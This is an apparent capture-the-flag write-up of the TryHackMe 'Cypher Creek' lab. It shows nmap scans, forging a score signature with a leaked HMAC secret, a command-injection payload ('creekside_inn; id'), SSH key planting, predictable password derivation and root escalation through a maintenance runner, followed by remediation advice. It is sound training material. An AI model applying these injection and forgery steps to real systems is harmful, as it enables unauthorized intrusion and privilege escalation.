
# Cypher Creek — TryHackMe Write-up

![Platform](https://img.shields.io/badge/Platform-TryHackMe-red)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![Category](https://img.shields.io/badge/Category-Boot2Root-blue)
![Status](https://img.shields.io/badge/Status-Completed-success)

## Overview

**Cypher Creek** is a Boot2Root challenge from TryHackMe Advent of Cyber 2026 — Side Quest 1.

The challenge involves investigating a web-based ransom recovery portal, identifying insecure client-side authentication, exploiting OS command injection, obtaining a stable SSH session, discovering predictable credential generation, and escalating privileges through an insecure root maintenance process.

| Information | Details |
|---|---|
| Platform | TryHackMe |
| Challenge | Cypher Creek |
| Event | Advent of Cyber 2026 — Side Quest 1 |
| Difficulty | Easy |
| Machine Type | Boot2Root |
| Points | 60 |
| Initial Access | OS Command Injection |
| Privilege Escalation | Insecure Root Maintenance Runner |

## Attack Chain

```text
Client-Side Secret Exposure
          |
          v
HMAC Score Validation Bypass
          |
          v
Authenticated Vault Session
          |
          v
OS Command Injection
          |
          v
Remote Command Execution as relay
          |
          v
SSH Key-Based Access
          |
          v
Predictable Operator Password
          |
          v
Operator Account
          |
          v
Root Maintenance Runner Abuse
          |
          v
Root Access
```

## Enumeration

### Port Scanning

Initial service discovery:

```bash
nmap -sC -sV -oN initial-scan.txt TARGET_IP
```

Full TCP port scan:

```bash
nmap -p- -T4 --min-rate 1000 -oN full-scan.txt TARGET_IP
```

Detailed service enumeration:

```bash
nmap -sC -sV -p22,31337 -oN service-enum.txt TARGET_IP
```

### Discovered Services

| Port | Service | Details |
|---|---|---|
| 22/tcp | SSH | OpenSSH 9.6p1 |
| 31337/tcp | HTTP | Werkzeug 3.1.9 / Python 3.12.3 |

## Exploitation

### 1. Client-Side HMAC Secret Exposure

The web application's JavaScript exposed the HMAC-SHA256 signing secret.

The application used this secret to sign the submitted game score before sending it to:

```text
POST /api/score
```

Because the secret was embedded in client-side JavaScript, it could be extracted and used to generate a valid signature.

### 2. Python-Based Score Authentication

A Python implementation reproduced the application's HMAC signing process.

```python
import hmac
import hashlib

secret = b"yeti-loves-round-numbers"
score = "50"

signature = hmac.new(
    secret,
    score.encode(),
    hashlib.sha256
).hexdigest()

print(signature)
```

The winning score was submitted to establish an authenticated session.

### 3. OS Command Injection

The recovery functionality accepted a household name through:

```text
POST /api/recover
```

Testing the input with:

```text
creekside_inn; id
```

confirmed command injection.

The response revealed that commands were executing under the `relay` account.

### 4. Interactive Python RCE

Instead of relying on commands entered into the browser's JavaScript console, Python was used to automate authentication and execute commands through the vulnerable endpoint.

The complete script is documented in the main write-up.

Its important components are:

- `requests.Session()` maintains the authenticated session.
- HMAC-SHA256 generates the required score signature.
- `input()` accepts commands interactively.
- The household parameter carries the appended shell command.
- The server response displays the command output.

The vulnerable input construction is:

```python
household = f"creekside_inn; {command}"
```

### 5. SSH Key-Based Access

A stable SSH session was established as `relay` using an Ed25519 key pair.

Key generation:

```bash
ssh-keygen -t ed25519 -f relay_key
```

SSH directory permissions:

```bash
chmod 700 /home/relay/.ssh
chmod 600 /home/relay/.ssh/authorized_keys
```

SSH login:

```bash
ssh -i relay_key relay@TARGET_IP
```

### 6. Operator Password Discovery

The utility `keygen.py` contained deterministic password-generation logic.

It derived the operator password using:

```text
SHA256(hostname + fixed rotation salt)
```

The generated password was then used to switch accounts:

```bash
su - operator
```

The actual generated password is intentionally omitted.

### 7. Privilege Escalation to Root

The root-owned maintenance runner processed files from:

```text
/home/operator/maintenance
```

It executed regular files owned by the operator account using:

```python
subprocess.run(["/bin/bash", path], timeout=10)
```

Because the operator could write to this directory, the privileged process could execute operator-controlled commands as root.

A harmless proof-of-execution verified the execution context.

The runner's insecure design provided the final privilege-escalation path.

## Security Findings

| Vulnerability | Security Impact |
|---|---|
| Client-side secret exposure | Authentication bypass |
| OS command injection | Remote command execution |
| Predictable password generation | Account compromise |
| Insecure privileged task runner | Root privilege escalation |

## Remediation

1. Never embed authentication secrets in client-side JavaScript.
2. Validate game state and signatures on the server.
3. Avoid passing untrusted input to shell commands.
4. Use safe process execution APIs and strict input validation.
5. Generate passwords using cryptographically secure randomness.
6. Store secrets securely instead of hardcoding them.
7. Never execute user-controlled scripts through privileged processes.
8. Restrict ownership and permissions on maintenance directories.

## Repository Structure

```text
Cypher-Creek/
│
├── README.md
├── Cypher_Creek_TryHackMe_Writeup.pdf
└── scripts/
    └── rce.py
```

## Disclaimer

This repository documents an authorized TryHackMe training environment.

All testing and exploitation techniques were performed against the assigned lab machine.

Do not use these techniques against systems without explicit authorization.

**Note:** Challenge flag values, session cookies, private SSH keys, and generated passwords are intentionally excluded from this repository.
